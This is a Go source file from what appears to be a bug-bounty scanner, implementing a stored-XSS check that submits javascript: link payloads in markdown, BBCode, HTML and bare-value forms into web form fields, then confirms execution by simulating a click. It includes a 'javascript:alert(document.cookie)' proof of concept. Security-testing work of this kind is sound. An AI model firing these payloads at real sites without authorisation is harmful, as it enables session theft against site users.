package storedxss

import (
	"context"
	"fmt"
	"net/http"
	"regexp"
	"strings"

	"bbtool/internal/htmlform"
	"bbtool/internal/modules/xssverify"
)

// dangerousSchemeHrefRe matches a real <a> tag whose href attribute
// value starts with a script-executing URI scheme (javascript:, or
// vbscript: for legacy IE-class targets). Used only as a structural
// check (does THIS tag look like a dangerous anchor at all) alongside
// hrefContainsDangerousScheme's own position/marker check -- never
// applied to the whole body on its own, which would risk matching
// coincidental unrelated text.
var dangerousSchemeHrefRe = regexp.MustCompile(`(?is)<a\b[^>]*\bhref\s*=\s*["']?\s*(?:javascript|vbscript):`)

// hrefContainsDangerousScheme reports whether body contains a REAL,
// unescaped anchor tag whose href value contains target (this run's
// exact "javascript:<marker>" string) -- confirming a rich-text/
// markdown/BBCode formatter genuinely converted submitted link syntax
// into an executable anchor. Deliberately does NOT reuse
// storedConfirmed: that helper proves a LITERAL payload survived
// verbatim, which is the wrong question here -- the submitted syntax
// (markdown/BBCode source) is expected to NOT survive verbatim at all
// if the formatter processed it; what must survive is the TRANSFORMED
// href it produces. A field that doesn't support this syntax (or
// escapes it) would show the raw source as inert text, which is
// correctly NOT a finding.
func hrefContainsDangerousScheme(body, contentType, target string) bool {
	if !looksLikeHTML(contentType, body) {
		return false
	}
	stripped := stripNonExecutableRegions(body)
	idx := strings.Index(stripped, target)
	if idx == -1 {
		return false
	}
	ltIdx := strings.LastIndexByte(stripped[:idx], '<')
	if ltIdx == -1 {
		return false
	}
	// The slice from the enclosing tag's own "<" through the END of
	// target (not just up to its start -- target itself begins with the
	// "javascript:"/"vbscript:" scheme the regex needs to see) must
	// itself look like "<a ... href=...javascript:" -- i.e. target is
	// genuinely sitting inside that tag's href value, not merely present
	// somewhere nearby in unrelated text.
	end := idx + len(target)
	return dangerousSchemeHrefRe.MatchString(stripped[ltIdx:end])
}

// schemeLinkVariant is one rich-text link syntax tried against a form
// field -- a target's formatter might support markdown, BBCode, or
// raw HTML links, so several are tried since there's no way to know
// which from outside.
type schemeLinkVariant struct {
	name  string
	build func(marker, target string) string
}

var schemeLinkVariants = []schemeLinkVariant{
	{"markdown link", func(marker, target string) string { return "[" + marker + "](" + target + ")" }},
	{"BBCode [url] tag", func(marker, target string) string { return "[url=" + target + "]" + marker + "[/url]" }},
	{"raw HTML anchor", func(marker, target string) string { return `<a href="` + target + `">` + marker + `</a>` }},
	// Found live (2026-09-26, PortSwigger Web Security Academy lab
	// "Stored XSS into anchor href attribute with double quotes
	// HTML-encoded"): the three variants above all assume the field is
	// free-text/rich-text CONTENT that a formatter converts into a link
	// -- but a dedicated "website"/"URL"/"homepage" profile field (an
	// extremely common real-world pattern) is instead placed DIRECTLY,
	// unmodified, into a template's own pre-existing <a href="...">
	// wrapper with zero transformation, so wrapping the payload in ANY
	// link syntax at all just corrupts it (the app's own template
	// produces href="[marker](javascript:marker)", never a real anchor).
	// This is exactly the lab's own sink: the "website" field's raw
	// value becomes <a id="author" href="THIS VALUE">. Confirmed live:
	// the lab HTML-encodes a literal double-quote in this field
	// (blocking any attribute-breakout) but never restricts the URI
	// scheme, so the bare, unwrapped value alone -- no quote/breakout
	// needed at all -- is already a complete, real, clickable
	// javascript: anchor. hrefContainsDangerousScheme's own structural
	// check (a real <a href="javascript:..."> tag, target sitting
	// genuinely inside it) is exactly as valid a proof here as it is
	// for the wrapped variants, so no new confirm logic is needed --
	// only this one additional payload shape.
	{"bare value (field's raw value goes directly into an existing href/src attribute, no link syntax needed)", func(marker, target string) string { return target }},
}

// TestDangerousSchemeLink submits each schemeLinkVariants entry into
// every visible field of form in turn, then checks whether the
// stored/rendered page contains a REAL, unescaped <a href="javascript:
// ..."> built from it -- proof the rich-text formatter doesn't
// restrict the URI scheme it allows in a rendered link, letting a real
// attacker payload execute for anyone who clicks the resulting link.
// Real, disclosed instances of this exact root cause: HackerOne
// #526325 (GitLab, a markdown relative-path quirk that accidentally
// produced a javascript: href from an innocuous "." character) and
// #409850 (Steam, a BBCode [url] tag accepting any URI scheme
// including custom protocol handlers).
func TestDangerousSchemeLink(ctx context.Context, client *http.Client, pageURL string, form htmlform.Form, targetField string, otherPages []string, verifier *xssverify.Verifier, onAttempt func(string)) []Finding {
	if client == nil {
		client = newClient(ctx)
	}
	for _, variant := range schemeLinkVariants {
		if ctx.Err() != nil {
			break
		}
		marker := randomMarker()
		// Store an EXECUTABLE javascript: href whose body sets this
		// attempt's OWN unique window flag (ExecutionScriptJS: no quotes,
		// per-attempt-marker-derived name, exactly the shape domxss's own
		// proven javascript:-href click-simulation uses) rather than an
		// inert text marker. The same stored anchor then serves BOTH
		// purposes at once: the structural proof (hrefContainsDangerousScheme
		// still finds a real, unescaped javascript: anchor carrying this
		// exact value) AND a real click-execution check -- navigating to the
		// stored page and simulating a real victim click on this exact
		// anchor actually runs window.<flag>=true. The flag name is derived
		// from this same marker, so the verifier needs nothing beyond the
		// marker to check it.
		target := "javascript:" + xssverify.ExecutionScriptJS(marker)
		syntax := variant.build(marker, target)

		// verifier is used two ways here. (1) Mandatory-screenshot fallback:
		// deriveExecPayloads always returns verifiable=false for this
		// javascript:-scheme checkValue shape (a real browser only ever
		// executes a javascript: href on a CLICK, never automatically on
		// page load, so the ordinary load-and-check exec path would always,
		// correctly, observe nothing), so the structural result still gets
		// its required plain screenshot. (2) NEW -- click-execution check:
		// because target now embeds this attempt's own ExecutionScriptJS
		// flag, submitAndCheck's anchorClickExecVerify path re-opens the
		// stored page and simulates a real victim click on that exact
		// anchor (xssverify.ConfirmAnchorClick, dangerousActionWords guard
		// preserved); if the flag fires, the finding is upgraded from
		// structurally-proven High to execution-confirmed Critical with a
		// real screenshot. On NO click-confirmation the structural
		// High/Exploited:true is KEPT, never downgraded -- a surviving,
		// unescaped javascript: anchor is already a real, one-click
		// exploitable bug on its own.
		if out := submitAndCheckWithManualPoC(ctx, client, pageURL, form, targetField, syntax, target, marker, otherPages, verifier, onAttempt, hrefContainsDangerousScheme, false, "",
			"Stored XSS via unrestricted link URI scheme ("+variant.name+") at %s",
			func(actionURL, checkURL, location, execNote string) string {
				return fmt.Sprintf("Submitting a %s pointing at a %q target into the %q field of the form at "+
					"%s (every other field filled with a realistic value), then fetching %s, found a real, unescaped "+
					"<a href=\"%s\"> anchor in the response -- %s. The rich-text formatter converts this link syntax "+
					"into a real, clickable anchor without restricting the URI scheme, so a real attacker payload "+
					"(e.g. javascript:fetch(...).then(...)) submitted the same way would execute for anyone who "+
					"clicks the resulting link. See HackerOne reports #526325 (GitLab) and #409850 (Steam) for "+
					"real-world instances of this exact root cause.%s",
					variant.name, target, targetField, actionURL, checkURL, target, location, execNote)
			}, "javascript:alert(document.cookie)", true, false); len(out) > 0 {
			return out
		}
	}
	return nil
}
